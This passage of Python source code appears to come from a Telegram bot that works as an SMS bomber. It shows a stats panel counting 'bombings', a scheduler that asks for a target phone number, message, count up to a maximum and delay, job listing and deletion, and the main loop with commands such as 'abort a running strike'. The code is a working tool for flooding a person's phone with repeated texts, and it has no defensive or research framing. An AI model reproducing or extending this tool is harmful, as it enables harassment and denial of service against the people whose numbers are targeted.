            f"{pe('check')} {sc('ꜱᴇɴᴛ')}: <b>{st.get('total_sent', 0)}</b>\n"
            f"{pe('cross')} {sc('ꜰᴀɪʟᴇᴅ')}: <b>{st.get('total_failed', 0)}</b>\n"
            f"{pe('comet')} {sc('ʀᴜɴꜱ')}: <b>{st.get('total_bombings', 0)}</b>\n"
            f"{pe('trophy')} {sc('ꜱᴜᴄᴄᴇꜱꜱ')}: <b>{rate}%</b>"), "chart"),
        reply_markup=back("admin:panel"), parse_mode=ParseMode.HTML)


# ── Scheduler flow ─────────────────────────────────────────
@R.callback_query(F.data == "admin:schedule")
async def cb_schedule(cq: types.CallbackQuery, state: FSMContext) -> None:
    await state.set_state(Form.sched_number)
    await cq.message.edit_text(styled_box("ɴᴇᴡ ᴊᴏʙ · 1/4 ᴛᴀʀɢᴇᴛ", (
        f"{pe('mail')} {sc('ꜱᴇɴᴅ ᴛʜᴇ ᴘʜᴏɴᴇ ɴᴜᴍʙᴇʀ')}\n\n"
        f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "mail"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.sched_number)
async def sched_number(msg: types.Message, state: FSMContext) -> None:
    number = msg.text.strip()
    if not re.fullmatch(r'\+?[0-9]{8,15}', number):
        return await msg.answer(f"{pe('cross')} {sc('ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ.')}",
                                parse_mode=ParseMode.HTML)
    await state.update_data(number=number)
    await state.set_state(Form.sched_message)
    await msg.answer(styled_box("ɴᴇᴡ ᴊᴏʙ · 2/4 ᴍᴇꜱꜱᴀɢᴇ", (
        f"{pe('doc')} {sc('ꜱᴇɴᴅ ᴛʜᴇ ꜱᴍꜱ ʙᴏᴅʏ')}\n\n"
        f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "sparkle"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.sched_message)
async def sched_message(msg: types.Message, state: FSMContext) -> None:
    if not msg.text or not msg.text.strip():
        return await msg.answer(f"{pe('cross')} {sc('ᴍᴇꜱꜱᴀɢᴇ ᴄᴀɴ’ᴛ ʙᴇ ᴇᴍᴘᴛʏ.')}",
                                parse_mode=ParseMode.HTML)
    await state.update_data(message=msg.text.strip())
    await state.set_state(Form.sched_count)
    await msg.answer(styled_box("ɴᴇᴡ ᴊᴏʙ · 3/4 ᴄᴏᴜɴᴛ", (
        f"{pe('refresh')} {sc('ʜᴏᴡ ᴍᴀɴʏ ꜱᴍꜱ?')} (<b>{MAX_COUNT}</b> {sc('ᴍᴀx')})\n\n"
        f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "bolt"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.sched_count)
async def sched_count(msg: types.Message, state: FSMContext) -> None:
    try:
        count = int(msg.text.strip())
    except Exception:
        return await msg.answer(f"{pe('cross')} {sc('ᴇɴᴛᴇʀ ᴀ ᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ.')}",
                                parse_mode=ParseMode.HTML)
    if not 1 <= count <= MAX_COUNT:
        return await msg.answer(f"{pe('cross')} {sc(f'ʀᴀɴɢᴇ ɪꜱ 1–{MAX_COUNT}.')}",
                                parse_mode=ParseMode.HTML)
    await state.update_data(count=count)
    await state.set_state(Form.sched_delay)
    await msg.answer(styled_box("ɴᴇᴡ ᴊᴏʙ · 4/4 ᴅᴇʟᴀʏ", (
        f"{pe('clock')} {sc('ʜᴏᴡ ʟᴏɴɢ ᴜɴᴛɪʟ ɪᴛ ꜰɪʀᴇꜱ?')}\n\n"
        f"<code>30m</code> · <code>2h</code> · <code>1d</code> · <code>1h30m</code>\n\n"
        f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "clock"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.sched_delay)
async def sched_delay(msg: types.Message, state: FSMContext) -> None:
    seconds = parse_delay(msg.text)
    if seconds < 30:
        return await msg.answer(f"{pe('cross')} {sc('ᴍɪɴɪᴍᴜᴍ ᴅᴇʟᴀʏ ɪꜱ 30 ꜱᴇᴄᴏɴᴅꜱ.')}",
                                parse_mode=ParseMode.HTML)
    fire_at = (datetime.now() + timedelta(seconds=seconds)).replace(microsecond=0)
    data = await state.get_data()
    await state.update_data(fire_at=fire_at.isoformat(), delay=seconds)
    await state.set_state(Form.sched_name)
    await msg.answer(styled_box("ᴊᴏʙ ʟᴀʙᴇʟ", (
        f"{pe('id')} {sc('ꜱᴇɴᴅ ᴀ ɴᴀᴍᴇ ᴏʀ')} <code>skip</code>\n\n"
        f"{pe('mail')} <code>{esc(data.get('number'))}</code>\n"
        f"{pe('refresh')} <b>{data.get('count')}</b> · {pe('hourglass')} {fmt_delay(seconds)}\n"
        f"{pe('clock')} {fire_at:%d.%m %H:%M:%S}"), "id"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.sched_name)
async def sched_name(msg: types.Message, state: FSMContext) -> None:
    label = msg.text.strip()
    data = await state.get_data()
    name = "—" if label.lower() == "skip" else label[:40]
    await state.update_data(name=name)
    await msg.answer(
        styled_box("ᴄᴏɴꜰɪʀᴍ ᴊᴏʙ", (
            f"{pe('id')} {esc(name)}\n"
            f"{pe('mail')} <code>{esc(data.get('number'))}</code>\n"
            f"{pe('refresh')} <b>{data.get('count')}</b>\n"
            f"{pe('clock')} {datetime.fromisoformat(data['fire_at']):%d.%m %H:%M:%S}"), "clock"),
        reply_markup=kb([[b("ᴀʀᴍ ᴊᴏʙ", "sched:create", S, "clock")],
                        [b("ᴄᴀɴᴄᴇʟ", "home", D, "cross")]]),
        parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "sched:create")
async def sched_create(cq: types.CallbackQuery, state: FSMContext) -> None:
    d = await state.get_data()
    if not all(d.get(k) for k in ("number", "message", "count", "fire_at")):
        await state.clear()
        return await cq.answer("❌ ꜱᴛᴀᴛᴇ ʟᴏꜱᴛ, ꜱᴛᴀʀᴛ ᴀɢᴀɪɴ.", show_alert=True)
    await state.clear()
    data = load()
    job = {
        "id": str(int(time.time() * 1000)),
        "user_id": cq.from_user.id,
        "number": d["number"],
        "message": d["message"],
        "count": int(d["count"]),
        "time": d["fire_at"],
        "name": d.get("name", "—"),
        "status": "pending",
    }
    data["schedules"].append(job)
    save(data)
    await cq.answer("⏰ ᴊᴏʙ ᴀʀᴍᴇᴅ")
    await cq.message.edit_text(
        styled_box("ᴊᴏʙ ᴀʀᴍᴇᴅ", (
            f"{pe('id')} {esc(job['name'])}\n"
            f"{pe('mail')} <code>{esc(job['number'])}</code>\n"
            f"{pe('clock')} {datetime.fromisoformat(job['time']):%d.%m %H:%M:%S}"), "clock"),
        reply_markup=back("admin:panel"), parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "admin:schedule_list")
async def cb_schedule_list(cq: types.CallbackQuery) -> None:
    data = load()
    jobs = [j for j in data.get("schedules", []) if j.get("status") == "pending"]
    if not jobs:
        return await cq.answer("❌ ɴᴏ ᴘᴇɴᴅɪɴɢ ᴊᴏʙꜱ.", show_alert=True)
    body = ""
    rows = []
    for j in jobs:
        left = max(0, int((datetime.fromisoformat(j["time"]) - datetime.now()).total_seconds()))
        body += (f"{pe('id')} {esc(j.get('name', '—'))}\n"
                 f"{pe('mail')} <code>{esc(j['number'])}</code> · {pe('refresh')} {j['count']}\n"
                 f"{pe('hourglass')} {fmt_delay(left)}\n\n")
        rows.append([b(f"ᴅᴇʟᴇᴛᴇ {j.get('name', j['id'])}", f"sched:del:{j['id']}", D, "trash")])
    rows.append([b("ʙᴀᴄᴋ", "admin:panel", P, "back")])
    await cq.message.edit_text(styled_box("ᴘᴇɴᴅɪɴɢ ᴊᴏʙꜱ", body, "hourglass"),
                               reply_markup=kb(rows), parse_mode=ParseMode.HTML)


@R.callback_query(F.data.startswith("sched:del:"))
async def sched_del(cq: types.CallbackQuery) -> None:
    job_id = cq.data.split(":", 2)[2]
    data = load()
    data["schedules"] = [j for j in data.get("schedules", []) if j["id"] != job_id]
    save(data)
    await cq.answer("🗑 ᴊᴏʙ ᴅᴇʟᴇᴛᴇᴅ")
    await cb_schedule_list(cq)


# ════════════════════════════════════════════════════════════
# MAIN
# ════════════════════════════════════════════════════════════
async def main() -> None:
    bot = Bot(BOT_TOKEN, session=SafeSession(),
              default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)

    me = await bot.get_me()
    log.info("@%s up (%s)", me.username, VERSION)

    await bot.set_my_commands([
        types.BotCommand(command="start", description="open the console"),
        types.BotCommand(command="stop", description="abort a running strike"),
        types.BotCommand(command="cancel", description="abort the current step"),
        types.BotCommand(command="premium", description="toggle animated emoji"),
        types.BotCommand(command="emojitest", description="verify emoji ids"),
    ])

    await start_scheduler(bot)
    try:
        await bot.send_message(OWNER_ID, styled_box(
            "ᴇɴɢɪɴᴇ ᴏɴʟɪɴᴇ",
            f"@{me.username} · {VERSION}\n{pe('cal')} {sc('ꜱᴄʜᴇᴅᴜʟᴇʀ ʀᴜɴɴɪɴɢ')}", "rocket"))
    except Exception:
        pass

    try:
        await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())
    finally:
        await stop_scheduler()
        await close_session()
        await bot.session.close()


if __name__ == "__main__":
    asyncio.run(main())
